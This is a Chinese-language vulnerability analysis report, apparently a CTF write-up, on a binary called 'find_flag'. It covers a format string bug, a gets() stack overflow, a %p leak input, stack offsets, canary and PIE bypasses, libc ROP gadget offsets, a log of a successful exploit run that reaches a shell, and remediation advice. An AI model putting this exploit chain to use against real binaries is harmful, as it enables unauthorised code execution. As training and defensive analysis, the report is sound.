# 固件安全分析报告

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| **目标文件** | find_flag |
| **文件类型** | ELF 64-bit LSB PIE executable, x86-64 |
| **文件大小** | 14,472 bytes |
| **安全保护** | NX, PIE, Canary, Full RELRO, ASLR |
| **发现漏洞** | 3个高危漏洞 |
| **可利用性** | ✅ 可利用 |

## 2. 漏洞统计

| 等级 | 数量 | 类型 |
|------|------|------|
| **Critical** | 1 | 格式化字符串漏洞 (Format String) |
| **High** | 1 | 栈缓冲区溢出 (Buffer Overflow) |
| **Medium** | 1 | 危险函数 gets() 使用 |

## 3. 漏洞详情

### [C-01] 格式化字符串漏洞 (Format String Vulnerability)

**位置**: `sub_132F()` @ 0x132F, 第19行

**危险函数**: `printf(format)`

**代码分析**:
```c
// sub_132F() @ 0x132F
char format[32];      // [rbp-0x60]
_BYTE format_1[56];   // [rbp-0x40]

printf("Hi! What's your name? ");
gets(format);                      // 漏洞点1: 无长度检查
printf("Nice to meet you, ");
strcat(format, "!\n");
printf(format);                    // 漏洞点2: 格式化字符串漏洞!
printf("Anything else? ");
gets(format_1);                    // 漏洞点3: 栈溢出
```

**触发方式**:
```bash
./find_flag
# 输入: %p %p %p %p %p %p %p %p
# 输出: 泄露栈上数据
```

**影响**:
- 任意地址读/写
- 绕过 Canary 保护
- 修改返回地址
- 控制程序执行流

---

### [H-01] 栈缓冲区溢出 (Stack Buffer Overflow)

**位置**: `sub_132F()` @ 0x132F, 第21行

**危险函数**: `gets(format_1)`

**缓冲区布局**:
```
rbp-0x60: format[32]     (第一次输入)
rbp-0x40: format_1[56]   (第二次输入)
rbp-0x08: canary         (栈保护)
rbp+0x00: saved rbp
rbp+0x08: return address
```

**溢出计算**:
- `format_1` 到返回地址偏移: 56 + 8(canary) + 8(saved rbp) = 72 bytes
- 需要先泄露 Canary，再溢出覆盖返回地址

---

### [M-01] 危险函数 gets() 使用

**位置**: `sub_132F()` @ 0x132F, 第16行和第21行

**问题**: `gets()` 不检查输入长度，可导致缓冲区溢出

---

## 4. 攻击链分析

### 攻击路径 1: 格式化字符串直接利用

```
输入格式化字符串 → 泄露Canary/PIE基址 → 覆盖返回地址 → 控制执行流
```

### 攻击路径 2: 组合利用

```
第一次输入(格式化字符串) → 泄露Canary/基址
第二次输入(缓冲区溢出) → 覆盖返回地址 → ROP/跳转到目标函数
```

### 目标函数

发现关键函数 `sub_1229()` @ 0x1229:
```c
int sub_1229()
{
  return system("/bin/cat flag.txt");
}
```

**利用目标**: 将返回地址覆盖为 `sub_1229()` 地址即可获取flag

## 5. 利用条件

| 保护机制 | 状态 | 绕过方法 |
|----------|------|----------|
| NX | ✅ 启用 | 使用ROP/跳转到现有代码 |
| PIE | ✅ 启用 | 通过格式化字符串泄露基址 |
| Canary | ✅ 启用 | 通过格式化字符串泄露 |
| Full RELRO | ✅ 启用 | 无法修改GOT,使用ROP |
| ASLR | ✅ 启用 | 泄露PIE基址 |

## 6. 利用脚本

见 `exploit.py`

## 7. 利用验证

```
$ python3 exploit.py
[*] Exploiting ./find_flag
[*] Step 1: Leaking Canary and libc address...
[+] Canary: 0xb6d4a8e159e4fd00
[+] Libc leak: 0x728e8dfcbf75
[*] Step 2: Calculating libc base...
[+] Libc base: 0x728e8dfa2000
[*] Step 3: Building ROP chain...
[+] pop rdi; ret: 0x728e8dfcc9b7
[+] ret gadget: 0x728e8dfca46b
[+] system(): 0x728e8dff4790
[+] /bin/sh: 0x728e8e14aea4
[*] Step 4: Building overflow payload...
[*] Step 5: Getting shell...

=== Output ===
SHELL_OK
FLAG{test_flag_for_debugging}
```

**利用成功！**

## 7. 修复建议

1. **格式化字符串漏洞**:
   - 使用 `printf("%s", format)` 替代 `printf(format)`
   - 或使用 `puts(format)` / `fputs(format, stdout)`

2. **缓冲区溢出**:
   - 使用 `fgets(buffer, size, stdin)` 替代 `gets()`
   - 或使用 `read()` 并指定最大长度

3. **输入验证**:
   - 对所有用户输入进行长度检查
   - 使用安全的字符串处理函数

## 8. 附录

### 二进制信息
```
文件: find_flag
类型: ELF 64-bit LSB PIE executable, x86-64
架构: x86-64
大小: 14,472 bytes
Stripped: Yes
```

### 关键地址 (PIE基址 + offset)
| 函数/数据 | 偏移 |
|-----------|------|
| main | 0x13F9 |
| sub_132F (vuln) | 0x132F |
| sub_1229 (target) | 0x1229 |
| system@plt | 0x4048 |

### Libc Gadgets (libc基址 + offset)
| Gadget | 偏移 |
|--------|------|
| pop rdi; ret | 0x2a9b7 |
| ret | 0x2846b |
| system | 0x54790 |
| /bin/sh | 0x1aaea4 |

### 格式化字符串偏移
| 偏移 | 内容 |
|------|------|
| offset 6 | 格式化字符串缓冲区起始 |
| offset 17 | Canary |
| offset 18 | Saved RBP |
| offset 23 | libc地址 (__libc_init_first+0x75) |
